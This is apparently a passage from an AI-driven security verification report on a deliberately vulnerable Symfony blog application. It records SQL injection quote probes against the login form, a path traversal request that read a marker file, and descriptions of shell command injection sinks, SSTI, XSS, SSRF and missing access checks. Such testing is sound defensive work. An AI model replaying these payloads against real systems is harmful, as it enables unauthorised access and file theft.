engine error: no
```

```http
POST /login HTTP/1.1
content-type: application/x-www-form-urlencoded

password=⟦anything⟧&email=⟦vrf7544f0e3%40test.com%27%27⟧

HTTP/1.1 200 OK
set-cookie: USER_PREF=[admin-1 session]; expires=Sat, 01-Jan-2028 09:22:11 GMT; Max-Age=31536000
content-type: text/html; charset=UTF-8

Visible text: Login My super Blog Home Login Register Forgot password? Login Invalid credentials My super Blog - 2027 Legal notice
```

**Step 5** · `POST /login` as anonymous → 200, 1471 bytes

```text
input, decoded: vrf7544f0e3@test.com"
engine error: no
```

```http
POST /login HTTP/1.1
content-type: application/x-www-form-urlencoded

password=⟦anything⟧&email=⟦vrf7544f0e3%40test.com%22⟧

HTTP/1.1 200 OK
set-cookie: USER_PREF=[admin-1 session]; expires=Sat, 01-Jan-2028 09:22:12 GMT; Max-Age=31536000
content-type: text/html; charset=UTF-8

Visible text: Login My super Blog Home Login Register Forgot password? Login Invalid credentials My super Blog - 2027 Legal notice
```

**Step 6** · `POST /login` as anonymous → 200, 1471 bytes

```text
input, decoded: vrf7544f0e3@test.com""
engine error: no
```

```http
POST /login HTTP/1.1
content-type: application/x-www-form-urlencoded

password=⟦anything⟧&email=⟦vrf7544f0e3%40test.com%22%22⟧

HTTP/1.1 200 OK
set-cookie: USER_PREF=[admin-1 session]; expires=Sat, 01-Jan-2028 09:22:12 GMT; Max-Age=31536000
content-type: text/html; charset=UTF-8

Visible text: Login My super Blog Home Login Register Forgot password? Login Invalid credentials My super Blog - 2027 Legal notice
```

**Step 7** · `POST /login` as anonymous → 200, 1471 bytes

```text
input, decoded: vrf7544f0e3@test.com`
engine error: no
```

```http
POST /login HTTP/1.1
content-type: application/x-www-form-urlencoded

password=⟦anything⟧&email=⟦vrf7544f0e3%40test.com%60⟧

HTTP/1.1 200 OK
set-cookie: USER_PREF=[admin-1 session]; expires=Sat, 01-Jan-2028 09:22:12 GMT; Max-Age=31536000
content-type: text/html; charset=UTF-8

Visible text: Login My super Blog Home Login Register Forgot password? Login Invalid credentials My super Blog - 2027 Legal notice
```

**Step 8** · `POST /login` as anonymous → 200, 1471 bytes

```text
input, decoded: vrf7544f0e3@test.com``
engine error: no
```

```http
POST /login HTTP/1.1
content-type: application/x-www-form-urlencoded

password=⟦anything⟧&email=⟦vrf7544f0e3%40test.com%60%60⟧

HTTP/1.1 200 OK
set-cookie: USER_PREF=[admin-1 session]; expires=Sat, 01-Jan-2028 09:22:12 GMT; Max-Age=31536000
content-type: text/html; charset=UTF-8

Visible text: Login My super Blog Home Login Register Forgot password? Login Invalid credentials My super Blog - 2027 Legal notice
```

**Step 9** · `POST /login` as anonymous → 200, 1471 bytes

```text
input, decoded: vrf7544f0e3@test.com'
engine error: no
```

```http
POST /login HTTP/1.1
content-type: application/x-www-form-urlencoded

password=⟦anything⟧&email=⟦vrf7544f0e3%40test.com%27⟧

HTTP/1.1 200 OK
set-cookie: USER_PREF=[admin-1 session]; expires=Sat, 01-Jan-2028 09:22:12 GMT; Max-Age=31536000
content-type: text/html; charset=UTF-8

Visible text: Login My super Blog Home Login Register Forgot password? Login Invalid credentials My super Blog - 2027 Legal notice
```

**Step 10** · `POST /login` as anonymous → 200, 1471 bytes

```text
input, decoded: vrf7544f0e3@test.com''
engine error: no
```

```http
POST /login HTTP/1.1
content-type: application/x-www-form-urlencoded

password=⟦anything⟧&email=⟦vrf7544f0e3%40test.com%27%27⟧

HTTP/1.1 200 OK
set-cookie: USER_PREF=[admin-1 session]; expires=Sat, 01-Jan-2028 09:22:13 GMT; Max-Age=31536000
content-type: text/html; charset=UTF-8

Visible text: Login My super Blog Home Login Register Forgot password? Login Invalid credentials My super Blog - 2027 Legal notice
```

**Step 11** · `POST /login` as anonymous → 200, 1471 bytes

```text
input, decoded: vrf7544f0e3@test.com"
engine error: no
```

```http
POST /login HTTP/1.1
content-type: application/x-www-form-urlencoded

password=⟦anything⟧&email=⟦vrf7544f0e3%40test.com%22⟧

HTTP/1.1 200 OK
set-cookie: USER_PREF=[admin-1 session]; expires=Sat, 01-Jan-2028 09:22:13 GMT; Max-Age=31536000
content-type: text/html; charset=UTF-8

Visible text: Login My super Blog Home Login Register Forgot password? Login Invalid credentials My super Blog - 2027 Legal notice
```

**Step 12** · `POST /login` as anonymous → 200, 1471 bytes

```text
input, decoded: vrf7544f0e3@test.com""
engine error: no
```

```http
POST /login HTTP/1.1
content-type: application/x-www-form-urlencoded

password=⟦anything⟧&email=⟦vrf7544f0e3%40test.com%22%22⟧

HTTP/1.1 200 OK
set-cookie: USER_PREF=[admin-1 session]; expires=Sat, 01-Jan-2028 09:22:13 GMT; Max-Age=31536000
content-type: text/html; charset=UTF-8

Visible text: Login My super Blog Home Login Register Forgot password? Login Invalid credentials My super Blog - 2027 Legal notice
```

**Step 13** · `POST /login` as anonymous → 200, 1471 bytes

```text
input, decoded: vrf7544f0e3@test.com`
engine error: no
```

```http
POST /login HTTP/1.1
content-type: application/x-www-form-urlencoded

password=⟦anything⟧&email=⟦vrf7544f0e3%40test.com%60⟧

HTTP/1.1 200 OK
set-cookie: USER_PREF=[admin-1 session]; expires=Sat, 01-Jan-2028 09:22:13 GMT; Max-Age=31536000
content-type: text/html; charset=UTF-8

Visible text: Login My super Blog Home Login Register Forgot password? Login Invalid credentials My super Blog - 2027 Legal notice
```

**Step 14** · `POST /login` as anonymous → 200, 1471 bytes

```text
input, decoded: vrf7544f0e3@test.com``
engine error: no
```

```http
POST /login HTTP/1.1
content-type: application/x-www-form-urlencoded

password=⟦anything⟧&email=⟦vrf7544f0e3%40test.com%60%60⟧

HTTP/1.1 200 OK
set-cookie: USER_PREF=[admin-1 session]; expires=Sat, 01-Jan-2028 09:22:13 GMT; Max-Age=31536000
content-type: text/html; charset=UTF-8

Visible text: Login My super Blog Home Login Register Forgot password? Login Invalid credentials My super Blog - 2027 Legal notice
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/login` as code.
- **Test** — Recorded 23 HTTP responses, including responses to syntax-breaking and balanced inputs, true and false conditions.
- **Result** — the true and false conditions got the same answer, so the answer does not show the injected condition.
- **Runtime test** — no result. No proof: the test ran, but the true and false conditions got the same answer, so the answer does not show the injected condition.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /login
Responses  baseline 200, 1471 B; crafted 200 · 200, 1471 B

the agent said: "The email field is concatenated unescaped into raw SQL; injecting a boolean predicate after closing the quote should change whether login succeeds (true: first user row matches and login succeeds) vs fails (false), evidenced by presence/absence of an invalid-credentials message, without naming any existing account."

experiment check: the true and false predicates did not separate the observation into two classes; apart from the sent value every answer is the same, the baseline's too, so the baseline matched no stored record that a condition could show or hide (VER-008): use as baseline the identifier of a record a test identity may read, or create the test's own record first  (plain: the true and false conditions got the same answer, so the answer does not show the injected condition)
```

</details>

Cross-run key `src/repository/userrepository.php|CWE-89` · files: `evidence/T-003-poc.har`, `evidence/T-003-sql-injection-in-login-credential-lookup-http-1.png` · [test details](#details-t-003)

### Command injection

<a id="t-002"></a>
#### 🟦 T-002 · Shell command injection

**Confirmed in code** (AppSec Analyzer, static analysis) · 🔴 Critical, unchanged

**Review** Technical QA needs attention

Runtime test: no result. Agent's assessment: The finding requires setting a custom HTTP Referer header on an unauthenticated GET / to inject shell metacharacters into the curl command at Analytics.php:32.

**Limits:** 2 of 2 locations tested. Undecided at `src/Services/Analytics.php:32`, `src/Controller/UserController.php:195`. The runtime test neither reproduced the weakness nor ruled it out.

[test details](#details-t-002)

##### 🟦 Location src/Services/Analytics.php:32

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🔴 Critical, unchanged | CWE-78 · injection | needs-attention | 2027-01-01 10:26 CET | [F-002](../assessment/appsec-assessment-vulnerable-symfony-standard.html#t-002) |

Runtime test: no result. Agent's assessment: The finding requires setting a custom HTTP Referer header on an unauthenticated GET / to inject shell metacharacters into the curl command at Analytics.php:32.

- **Saved runtime verdict:** `inconclusive`, low confidence

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input as code.
- **Test** — No HTTP response was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent's assessment: The finding requires setting a custom HTTP Referer header on an unauthenticated GET / to inject shell metacharacters into the curl command at Analytics.php:32.

Cross-run key `src/services/analytics.php|CWE-78`

##### 🟦 Location src/Controller/UserController.php:195

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🔴 Critical, unchanged | CWE-78 · injection | needs-attention | 2027-01-01 10:44 CET | [F-002](../assessment/appsec-assessment-vulnerable-symfony-standard.html#t-002) |

Runtime test: no result. Agent's assessment: Source confirms the real sink: resizeAvatar() (line 195) builds 'convert '.$avatarFile.' -resize 200x200 '.$avatarFile and shell_exec()s it, where $avatarFile is derived from $user-&gt;getAvatar(), a filename set in uploadAvatar() from the up….

- **Saved runtime verdict:** `inconclusive`, low confidence

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input as code.
- **Test** — No HTTP request was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent's assessment: Source confirms the real sink: resizeAvatar() (line 195) builds 'convert '.$avatarFile.' -resize 200x200 '.$avatarFile and shell_exec()s it, where $avatarFile is derived from $user-&gt;getAvatar(), a filename set in upload….

Cross-run key `src/services/analytics.php|CWE-78`

### Access control

<a id="t-005"></a>
#### ⚪ T-005 · Admin operations lack a role check — AdminController.php:32

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| ⚪ **Weakness only** (AppSec Analyzer, static analysis) | 🔴 Critical, unchanged | CWE-862 · access control | not-reviewed | 2027-01-01 10:27 CET | [F-005](../assessment/appsec-assessment-vulnerable-symfony-standard.html#t-005) |

Runtime test: no result. Agent stuck: the Verifier refused its steps repeatedly, the last a request this finding may not send. A new run may get further.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — No HTTP request was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Agent stuck: the Verifier refused its steps repeatedly, the last a request this finding may not send.

Cross-run key `src/controller/admincontroller.php|CWE-862` · [test details](#details-t-005)

<a id="t-020"></a>
#### ⚪ T-020 · Missing ownership checks on user account routes — UserController.php:41

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| ⚪ **Weakness only** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-639 · access control | clear | 2027-01-01 10:31 CET | [F-020](../assessment/appsec-assessment-vulnerable-symfony-standard.html#t-020) |

Runtime test: no result. No proof: only account-1 sent requests; the comparison with another account is missing.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 4 | `GET /user` | account-1 | 200, 3357 bytes |
| 5 | `GET /user` | account-1 | 200, 3357 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/user/email/{user}` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 2 HTTP responses.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** No proof: only account-1 sent requests; the comparison with another account is missing.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /user/email/{user}

the agent said: "An authenticated user can change another user's email via POST /user/email/{user} without an ownership check, since the controller never compares $user to the session user."
```

</details>

Cross-run key `src/controller/usercontroller.php|CWE-639` · files: `evidence/T-020-poc.har`, `evidence/T-020-missing-ownership-checks-on-user-account-routes-http-1.png` · [test details](#details-t-020)

<a id="t-028"></a>
#### ⚪ T-028 · Avatar deletion lacks ownership check — UserController.php:152

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| ⚪ **Weakness only** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-639 · access control | clear | 2027-01-01 10:35 CET | [F-028](../assessment/appsec-assessment-vulnerable-symfony-standard.html#t-028) |

Runtime test: no result. No proof: only account-2 sent requests; the comparison with another account is missing.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 10 | `GET /user` | account-2 | 200, 3352 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/user/avatar/delete/{user}` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 1 HTTP response. Request entries without a recorded response: 1.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** No proof: only account-2 sent requests; the comparison with another account is missing.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /user/avatar/delete/{user}

the agent said: "Account-1 can delete account-2's avatar by calling GET /user/avatar/delete/{id} with account-2's id, since the handler never compares $user to the caller."
```

</details>

Cross-run key `src/controller/usercontroller.php|CWE-639` · files: `evidence/T-028-778b6221082e6bd2-poc.har`, `evidence/T-028-778b6221082e6bd2-avatar-deletion-lacks-ownership-check-http-1.png` · [test details](#details-t-028)

<a id="t-025"></a>
#### ⚪ T-025 · Public phpinfo page — public/info.php:2

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| ⚪ **Weakness only** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-200 · access control | needs-attention | 2027-01-01 10:42 CET | [F-025](../assessment/appsec-assessment-vulnerable-symfony-standard.html#t-025) |

Runtime test: no result. No proof: the agent's confirmation failed the proof check: the request without credentials did not receive the identical answer account-1 received; an answer that changes between requests or names the signed-in user is never identical; if it changes between requests, a test_resources entry with anonymous_only: true and a text the answer always shows can prove it.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `GET /info.php` | account-1 | 200, 89009 bytes |
| **3** | `GET /info.php` | anonymous | 200, 88081 bytes |
| **4** | `GET /vrff5c36ec8210bdecd` | anonymous | 404, 993 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-025-d8a7c8d8353588e8-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 3, which is not an exact quote from its recorded answer. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 2.

```text
Test agent's account: An unauthenticated request to /info.php returns a full phpinfo() page revealing PHP 8.1.2 configuration details, while a random nearby path correctly returns 404, showing the exposure is specific to /info.php and requires no credentials.
```

**Attack · step 3** · `GET /info.php` as anonymous → 200, 88081 bytes

```text
Test agent: Unauthenticated GET to /info.php returns 200 with phpinfo() HTML output
⟦HTTP/1.1 200 OK⟧: phpinfo page served without authentication
```

```http
GET /info.php HTTP/1.1

⟦HTTP/1.1 200 OK⟧
content-type: text/html; charset=UTF-8
```

**Control · step 4** · `GET /vrff5c36ec8210bdecd` as anonymous → 404, 993 bytes

```text
Test agent: Unauthenticated GET to an unrelated random path returns 404, confirming normal routing
```

```http
GET /vrff5c36ec8210bdecd HTTP/1.1

HTTP/1.1 404 Not Found

[body not kept: compared in code only (VER-057)]
```

**Normal request · step 2** (signed-in account) · `GET /info.php` as account-1 → 200, 89009 bytes

```http
GET /info.php HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=UTF-8

[body not kept: compared in code only (VER-057), 89009 bytes]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/info.php` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 3 HTTP responses. Request entries without a recorded response: 1.
- **Result** — the request without credentials did not receive the identical answer account-1 received; an answer that changes between requests or names the signed-in user is never identical; if it changes between requests, a test_resources entry with anonymous_only: true and a text the answer always shows can prove it.
- **Verdict** — 🟡 **Undecided.** No proof: the agent's confirmation failed the proof check: the request without credentials did not receive the identical answer account-1 received; an answer that changes between requests or names the signed-in user is never identical; if ….

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /info.php
Responses  crafted 200, 89009 B · 200, 88081 B · 404, 993 B

the agent said: "phpinfo() output at /info.php is returned identically to an unauthenticated request as to a signed-in account, confirming public exposure of PHP configuration without requiring a signed-in account."

experiment check: the request without credentials did not receive the identical answer account-1 received; an answer that changes between requests or names the signed-in user is never identical; if it changes between requests, a test_resources entry with anonymous_only: true and a text the answer always shows can prove it
verdict not accepted: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066)
verdict not accepted: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066)
```

</details>

Cross-run key `public/info.php|CWE-200` · files: `evidence/T-025-d8a7c8d8353588e8-poc.har`, `evidence/T-025-d8a7c8d8353588e8-public-phpinfo-page-http-1.png`, `evidence/T-025-d8a7c8d8353588e8-public-phpinfo-page-http-2.png` · [test details](#details-t-025)

<a id="t-021"></a>
#### 🟨 T-021 · Admin actions without in-controller role check — AdminController.php:28

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-862 · access control | clear | 2027-01-01 10:30 CET | [F-021](../assessment/appsec-assessment-vulnerable-symfony-standard.html#t-021) |

**Why not confirmed:** No proof: only account-1 sent requests; the comparison with another account is missing.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **5** | `GET /admin` | account-1 | 403, 993 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-021-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Step 5** · `GET /admin` as account-1 → 403, 993 bytes

```http
GET /admin HTTP/1.1

HTTP/1.1 403 Forbidden
content-type: text/html; charset=UTF-8

Visible text: An Error Occurred: Forbidden Oops! An Error Occurred The server returned a "403 Forbidden". Something is broken. Please let us know what you were doing when this error occurred. We will fix it as soon as possible. Sorry for any inconvenience caused.
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 1 HTTP response. Request entries without a recorded response: 1.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** No proof: only account-1 sent requests; the comparison with another account is missing.

Cross-run key `src/controller/admincontroller.php|CWE-862` · files: `evidence/T-021-poc.har`, `evidence/T-021-admin-actions-without-in-controller-role-check-http-1.png` · [test details](#details-t-021)

### Template injection

<a id="t-006"></a>
#### ⚪ T-006 · Server-side template injection — TemplateFromStringExtension.php:22

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| ⚪ **Weakness only** (AppSec Analyzer, static analysis) | 🔴 Critical, unchanged | CWE-1336 · injection | not-reviewed | 2027-01-01 10:36 CET | [F-006](../assessment/appsec-assessment-vulnerable-symfony-standard.html#t-006) |

Runtime test: no result. Limit reached: the test agent's steps for this finding; raise them with --max-attempts.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 4 | `GET /` | account-1 | 200, 13404 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input as code.
- **Test** — Recorded 1 HTTP response. Request entries without a recorded response: 2.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Limit reached: the test agent's steps for this finding; raise them with --max-attempts.

Cross-run key `src/twig/templatefromstringextension.php|CWE-1336` · files: `evidence/T-006-poc.har`, `evidence/T-006-server-side-template-injection-http-1.png` · [test details](#details-t-006)

### Cross-Site Scripting (XSS)

<a id="t-011"></a>
#### ⚪ T-011 · Stored XSS in post comments — post.html.twig:40

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| ⚪ **Weakness only** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-79 · XSS | clear | 2027-01-01 10:37 CET | [F-011](../assessment/appsec-assessment-vulnerable-symfony-standard.html#t-011) |

Runtime test: no result. Agent's assessment: The only evidenced write route for this finding, POST /post/{post}/comment, requires naming an existing post by its numeric id in the URL path.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 1 | `GET /` | account-1 | 200, 13404 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 1 HTTP response. Request entries without a recorded response: 1.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Agent's assessment: The only evidenced write route for this finding, POST /post/{post}/comment, requires naming an existing post by its numeric id in the URL path.

Cross-run key `templates/blog/post.html.twig|CWE-79` · files: `evidence/T-011-poc.har`, `evidence/T-011-stored-xss-in-post-comments-http-1.png` · [test details](#details-t-011)

### Server-Side Request Forgery (SSRF)

<a id="t-017"></a>
#### 🟦 T-017 · SSRF — Avatar.php:18

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-918 · SSRF | clear | 2027-01-01 10:39 CET | [F-017](../assessment/appsec-assessment-vulnerable-symfony-standard.html#t-017) |

Runtime test: no result. Agent's assessment: The only evidenced route for this finding, POST /user/avatar/url/{user}, requires the target user's numeric id in the URL path.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence
- **Deviation:** Could not execute the planned POST because the route's mandatory {user} path segment always names an existing record id, which the write-permission rule disallows; no alternate self-referencing path was evidenced in source to substitute.

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 1 | `GET /user/profile` | account-1 | 404, 993 bytes |
| 3 | `GET /user` | account-1 | 200, 3357 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 2 HTTP responses. Request entries without a recorded response: 1.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent's assessment: The only evidenced route for this finding, POST /user/avatar/url/{user}, requires the target user's numeric id in the URL path.

Cross-run key `src/services/avatar.php|CWE-918` · files: `evidence/T-017-poc.har`, `evidence/T-017-ssrf-http-1.png` · [test details](#details-t-017)

### Path traversal

<a id="t-014"></a>
#### 🟥 T-014 · Path traversal in legal content file read — BlogController.php:95

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report | Evidence review |
| --- | --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, high confidence | 🟠 High, unchanged | CWE-22 · path traversal | not-reviewed | 2027-01-01 10:39 CET | [F-014](../assessment/appsec-assessment-vulnerable-symfony-standard.html#t-014) | 1 open evidence issue · Evidence review stopped |

**What the test showed:** Path traversal, because the answer holds the content of the operator's marker file.

- ✓ **Why this proves it:** The answer holds the content of the operator's marker file, which the request must not be able to read.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **1** | `GET /legal/content?p=..%2F..%2F..%2F..%2F..%2F..%2Ftmp%2Fverifier-marker.txt` | anonymous | 200, 32 bytes |

##### Evidence images

![Evidence image evidence/T-014-e295a1d526895c69-path-traversal-in-legal-content-file-read-http-1.png](evidence/T-014-e295a1d526895c69-path-traversal-in-legal-content-file-read-http-1.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-014-e295a1d526895c69-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 1, which is not an exact quote from its recorded answer.

```text
Test agent's account: An unauthenticated request to /legal/content with a traversal sequence in the p query parameter caused the server to read and return a file outside the intended templates/legal directory (the operator's marker file), confirming arbitrary file read via path traversal.
```

**Attack · step 1** · `GET /legal/content?p=..%2F..%2F..%2F..%2F..%2F..%2Ftmp%2Fverifier-marker.txt` as anonymous → 200, 32 bytes

```text
Test agent: Unauthenticated request to /legal/content with traversal in p parameter returned the marker file content
Verifier's observation: marker file read
```

```http
GET /legal/content?p=../../../../../../tmp/verifier-marker.txt HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=UTF-8
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 1 HTTP response.
- **Result** — The response contained the content of the marker file.
- **Verdict** — 🔴 **Verified.**

Cross-run key `src/controller/blogcontroller.php|CWE-22` · files: `evidence/T-014-e295a1d526895c69-exchanges.json`, `evidence/T-014-e295a1d526895c69-poc.har`, `evidence/T-014-e295a1d526895c69-path-traversal-in-legal-content-file-read-http-1.png` · [test details](#details-t-014)

## Appendix: test details

The test agent's plan and own words and the evidence review, per finding. They are not proof: a verdict rests only on the steps the Verifier checked.

<a id="details-t-012"></a>
<details>
<summary>T-012: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /search
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 16
  path: /search
  hypothesis: The s parameter is concatenated unescaped into a LIKE clause; injecting a closing quote and boolean
    predicate should change whether results are returned, proving SQL injection.
```

**Test agent's explanation** (not proof)

```text
The /search endpoint's s parameter is concatenated unescaped into raw SQL LIKE clauses (confirmed via source read). Boolean injection controls using OR (true) vs OR (false) predicates within a closed string literal produced stable, repeated differing responses: true-predicate requests returned full article listings while false-predicate requests returned 'No post found.' across two repeated pairs, consistent with SQL injection altering the query logic.
```

**Other observations** (not verified)

```text
The raw control-character probe (quotes/backticks) did not raise a distinguishable engine error, but the boolean OR-predicate template produced a clean, repeatable, two-way split in response content and length, confirming the injection.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-012-sql-injection-in-blog-search-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-003"></a>
<details>
<summary>T-003: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /login
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 17
  path: /login
  hypothesis: 'The email field is concatenated unescaped into raw SQL; injecting a boolean predicate after closing
    the quote should change whether login succeeds (true: first user row matches and login succeeds) vs fails (false),
    evidenced by presence/absence of an invalid-credentials message, without naming any existing account.'
```

**Test agent's explanation** (not proof)

```text
The control-character probe (steps 3-14) found no syntax-breaking metacharacter that produced a distinguishable engine error versus its balanced counterpart, despite two full repetitions. A subsequent boolean-injection experiment (steps 17-27) using sql_template on the email field also failed to produce any divergence between true and false predicate controls across two repetitions; baseline, true and false all returned identical status and length, because the baseline email does not correspond to any stored row so no predicate could ever change which row matches. No known, permitted account email is available to use as a baseline that would match an existing row without naming another account's record in the request, and the test identity account-1 returned 404 on /profile, giving no confirmed email to substitute. Without a baseline that matches a stored record, the required two-class split (VER-008) cannot be produced, and source inspection alone is not runtime proof. The finding cannot be confirmed or ruled out with the available evidence and request budget.
```

**Other observations** (not verified)

```text
Source at UserRepository.php:74 shows raw string concatenation of $email into SQL with an empty bound-parameter array, consistent with the reported sink, but no runtime engine error or boolean-response split was observed to confirm exploitability.
Test identity account-1 returned 404 for /profile, so no owned record's email was available to use as a matching baseline for the boolean test.
Prerequisite read: GET /profile, a request this finding's test needed but the assessment does not name (VER-047).
Experiment without proof: no syntax-breaking metacharacter raised a backend engine error; a generic failure or a validation message is not proof
Experiment without proof: the true and false predicates did not separate the observation into two classes; apart from the sent value every answer is the same, the baseline's too, so the baseline matched no stored record that a condition could show or hide (VER-008): use as baseline the identifier of a record a test identity may read, or create the test's own record first
```

#### Technical QA

clear. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 28 (open). Boolean predicate true/false variants against a non-existent baseline email produced identical responses, leaving the hypothesis neither confirmed nor refuted; a baseline matching an existing (owned) test identity was not tried.
QA interpretation from review 2. Step 30 (observed). Attempt to locate account-1's registered email via /profile returned 404, giving no usable baseline email for the boolean-predicate test.
